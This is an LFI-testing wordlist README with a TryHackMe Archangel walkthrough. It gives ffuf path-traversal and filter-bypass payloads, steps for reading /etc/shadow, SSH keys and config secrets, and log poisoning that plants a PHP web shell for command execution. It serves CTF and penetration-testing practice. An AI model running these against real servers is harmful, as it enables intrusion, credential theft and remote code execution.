# LFI wordlists

Wordlists for testing Local File Inclusion (LFI) with ffuf.
For labs, CTFs and authorised penetration tests only.

| File | Lines | Use |
|---|---|---|
| `lfi-linux-full.txt` | 3,589 | Step 1 on Linux: find a payload that gets past the filter |
| `lfi-windows.txt` | 3,892 | Step 1 on Windows |
| `lfi-files-full.txt` | 413 | Step 2 on Linux: find readable files once a payload works |

## Step 1: find a way in

```bash
# Linux
ffuf -u 'http://<host>/<page>?<param>=/<path>/FUZZ' -w lfi-linux-full.txt -c -mr 'root:x:|cm9vdDp4'

# Windows
ffuf -u 'http://<host>/<page>?<param>=FUZZ' -w lfi-windows.txt -c -mr '\[fonts\]'

# Link shows no path? Leave it out
ffuf -u 'http://<host>/<page>?<param>=FUZZ' -w lfi-linux-full.txt -c -mr 'root:x:|cm9vdDp4'

# Example
ffuf -u 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/FUZZ' -w lfi-linux-full.txt -c -mr 'root:x:|cm9vdDp4'
```

No hits?

```bash
# Try another file, in case "passwd" is blocked
sed 's#etc/passwd#etc/hosts#g' lfi-linux-full.txt > lfi-linux-hosts.txt
ffuf -u 'http://<host>/<page>?<param>=/<path>/FUZZ' -w lfi-linux-hosts.txt -c -mr '127\.0\.0\.1'

# Look for odd sizes instead of text (same size many times? add -fs <size>)
ffuf -u 'http://<host>/<page>?<param>=/<path>/FUZZ' -w lfi-linux-full.txt -c -ac
```

## Step 2: find readable files

> **Switch wordlists here:** step 2 uses `lfi-files-full.txt`, not `lfi-linux-full.txt`.

Take the shortest hit, remove `etc/passwd`, and put `FUZZ` in its place:

```bash
# Linux
ffuf -u 'http://<host>/<page>?<param>=/<path>/<bypass>FUZZ' -w lfi-files-full.txt -c -ac

# Windows
ffuf -u 'http://<host>/<page>?<param>=FUZZ' -w /usr/share/wordlists/SecLists/Fuzzing/LFI/Windows/Windows-Paths.txt -enc 'FUZZ:urlencode' -c -ac

# Link shows no path? Leave it out
ffuf -u 'http://<host>/<page>?<param>=<bypass>FUZZ' -w lfi-files-full.txt -c -ac

# Example
ffuf -u 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//FUZZ' -w lfi-files-full.txt -c -ac
```

## What to look at first

Step 2 can return 50 or more files. Most are noise, so check these first:

| Priority | File | Look for | Next step |
|---|---|---|---|
| 1 | `access.log`, `error.log`, `auth.log`, `vsftpd.log`, `mail.log`, `var/mail/...` | Can you read it? | Log poisoning, which can lead to a shell |
| 1 | `id_rsa`, `id_ed25519` | A private key | `chmod 600 key`, then `ssh -i key user@host` |
| 1 | `tomcat-users.xml`, `event_socket.conf.xml`, `debian.cnf`, `redis.conf`, `.env`, `.htpasswd` | Passwords | Try them on every service and user |
| 1 | `etc/shadow` | Password hashes | Crack with john or hashcat |
| 2 | `etc/passwd` | Users with `/bin/bash` or `/bin/sh` | Make a user list, then check each user's `.ssh` folder |
| 2 | `etc/ssh/sshd_config` | `AllowUsers`, `PermitRootLogin`, `PasswordAuthentication` | Tells you who can log in with SSH, and how |
| 2 | `etc/crontab` | Scripts in odd places such as `/opt` or `/home` | Read the script. Once you have a shell, check if you can edit it |
| 2 | `sites-enabled/...`, `apache2.conf`, `nginx.conf` | Other sites, folders and log paths | Visit them, and test them too |
| 2 | `proc/self/cmdline`, `proc/self/environ` | Passwords, and how the app was started | Try any password you find |
| 3 | `proc/net/tcp`, `proc/net/fib_trie`, `etc/hosts` | Internal ports, IPs and hostnames | Useful after you have a shell |
| 3 | `os-release`, `proc/version` | System and kernel version | Useful for privilege escalation |

**Usually safe to skip:** `cpuinfo`, `meminfo`, `interrupts`, `loadavg`, `partitions`, `fstab`, `issue`, `rpc`, `resolv.conf`, `nsswitch.conf`, `lastlog`, `wtmp`, `utmp`.

### Show only the interesting ones

Add `-s` to the step 2 command to print just the file names, save them, then filter:

```bash
ffuf -u 'http://<host>/<page>?<param>=/<path>/<bypass>FUZZ' -w lfi-files-full.txt -ac -s | tee found.txt
grep -E '(access|error)[._]log|auth\.log|ftpd.*log|mail|id_(rsa|ed25519)|shadow|passwd|tomcat-users|event_socket|debian\.cnf|redis\.conf|\.env|sshd_config|crontab|sites-|(apache2|httpd|nginx)\.conf|self/(cmdline|environ)' found.txt
```

### Things that are not in the list

- **Users' own files.** Take the names from `etc/passwd` and try `home/<user>/.ssh/id_rsa` and `home/<user>/.bash_history`.
- **PHP files.** They run instead of showing their code, so read them like this:

```bash
curl -s 'http://<host>/<page>?<param>=php://filter/convert.base64-encode/resource=/<path>/<file>.php'
echo '<base64>' | base64 -d
```

### Log poisoning

Use this if step 2 finds a readable `access.log`. Copy the PHP exactly, and do not use double quotes inside it.

```bash
# 1. Put a harmless test in the log
curl -s -o /dev/null -A 'LOGTEST<?php echo 7*7; ?>' 'http://<host>/'

# 2. LOGTEST49 means your PHP runs
curl -s 'http://<host>/<page>?<param>=/<path>/<bypass>var/log/apache2/access.log' | grep -a LOGTEST

# 3. Run a command
curl -s -o /dev/null -A 'CMDTEST<?php system($_GET[0]); ?>' 'http://<host>/'
curl -s 'http://<host>/<page>?<param>=/<path>/<bypass>var/log/apache2/access.log&0=id' | grep -a CMDTEST
```

Example (Archangel):

```bash
# 1. Put a harmless test in the log
curl -s -o /dev/null -A 'LOGTEST<?php echo 7*7; ?>' 'http://mafialive.thm/'

# 2. LOGTEST49 means your PHP runs
curl -s 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log' | grep -a LOGTEST

# 3. Run a command
curl -s -o /dev/null -A 'CMDTEST<?php system($_GET[0]); ?>' 'http://mafialive.thm/'
curl -s 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//var/log/apache2/access.log&0=id' | grep -a CMDTEST
```

## Worked example: Archangel (TryHackMe)

Add the hostname first, or nothing will load:

```bash
echo '<target-ip> mafialive.thm' | sudo tee -a /etc/hosts
```

The site's normal link names a file, so it is worth testing for LFI:

```
http://mafialive.thm/test.php?view=/var/www/html/development_testing/mrrobot.php
```

| Part | Meaning |
|---|---|
| `test.php` | The page |
| `view` | The parameter that loads a file |
| `/var/www/html/development_testing/` | The folder this site insists on, so it stays in front of `FUZZ` |

**Step 1: find a way in**

```bash
ffuf -u 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/FUZZ' -w lfi-linux-full.txt -c -mr 'root:x:|cm9vdDp4'
```

Shortest hit:

```
..//..//..//..//etc/passwd
```

**Step 2: find readable files**

> **Switch wordlists here:** step 2 uses `lfi-files-full.txt`, not `lfi-linux-full.txt`.

Remove `etc/passwd` from the hit and put `FUZZ` there:

```bash
ffuf -u 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//FUZZ' -w lfi-files-full.txt -c -ac
```

This returned about 40 files. The ones worth a closer look were:

- `var/log/apache2/access.log`: readable, so log poisoning is possible
- `etc/crontab`: runs `/opt/helloworld.sh` every minute as the user `archangel`
- `etc/ssh/sshd_config`: who can log in with SSH
- `etc/apache2/sites-enabled/000-default.conf`: other sites on the server

**Read one of them**

```bash
curl -s 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//etc/crontab'
```

## How the payload works

### Why four `..`?

Each `..` goes up one folder. The site starts four folders deep, so it takes four to reach the top (`/`):

| Payload so far | You are in |
|---|---|
| (start) | `/var/www/html/development_testing` |
| `..//` | `/var/www/html` |
| `..//..//` | `/var/www` |
| `..//..//..//` | `/var` |
| `..//..//..//..//` | `/` |

From `/`, you can go down into any file, such as `etc/passwd`.

- **Count the folders** in the path: that is the minimum number of `..` you need.
- **Too many is fine.** Linux stays at `/`. Too few does not work.
- **Path not shown?** Use 8 or more, or let step 1 find it.

### Why `..//` and not `../`?

This site blocks the text `../..`. The extra slash breaks that text up, and Linux treats `//` the same as `/`.
Other sites have other filters, or none, so always copy the payload that step 1 finds.

| Style | Use when the filter... |
|---|---|
| `../` | Is not there |
| `..//` | Blocks the text `../..` |
| `....//` | Deletes `../` once |
| `..%2f` | Looks for a plain `../` before decoding |
| `%252e%252e%252f` | Decodes once, checks, then decodes again |
| `%00` at the end | Adds an extension such as `.php` (PHP before 5.3.4) |

### ffuf options

| Option | Meaning |
|---|---|
| `-u` | The address to test |
| `FUZZ` | Replaced by each line of the wordlist |
| `-w` | The wordlist |
| `-c` | Coloured output |
| `-mr 'root:x:'` | Show only pages containing this text, which is in every Linux `/etc/passwd` |
| `cm9vdDp4` | `root:x` in Base64, for the `php://filter` payloads |
| `-ac` | Work out what a "not found" page looks like and hide it |
| `-s` | Print only the results, without the banner |
| `-enc 'FUZZ:urlencode'` | Encode spaces and backslashes in Windows paths |
| `-fs <size>` | Hide pages of this size, if `-ac` hides too much or too little |

## Credits

`lfi-linux-full.txt` and `lfi-files-full.txt` include entries from `LFI-Jhaddix.txt` in
[SecLists](https://github.com/danielmiessler/SecLists), used under the MIT License.
See `LICENSE-SecLists`.